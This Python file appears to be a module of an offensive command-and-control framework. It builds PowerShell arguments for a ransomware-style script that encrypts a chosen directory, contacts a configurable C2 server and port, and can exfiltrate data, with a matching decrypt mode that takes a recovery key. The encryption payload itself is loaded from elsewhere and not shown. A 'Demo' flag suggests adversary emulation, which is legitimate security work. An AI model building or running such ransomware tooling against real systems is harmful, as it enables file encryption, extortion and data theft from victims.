from simaptic.server.core.module_context import ModuleContext
from simaptic.server.core.module_models import ModuleResult


class Module:
    @staticmethod
    def generate(context: ModuleContext) -> ModuleResult:
        params = context.params
        mode_flag = "-e" if params["Mode"] == "Encrypt" else "-d"
        args = f"$args = @('{mode_flag}', '{params['Directory']}'"

        if params["Mode"] == "Encrypt":
            args += f", '-s', '{params['C2Server']}', '-p', '{params['C2Port']}'"
            if params.get("Exfiltrate"):
                args += ", '-x'"
            if params.get("Demo"):
                args += ", '-demo'"

        elif params["Mode"] == "Decrypt":
            args += f", '-k', '{params['RecoveryKey']}'"

        args += ")\n"

        script = args + context.load_script()
        return context.finish_inline(script)
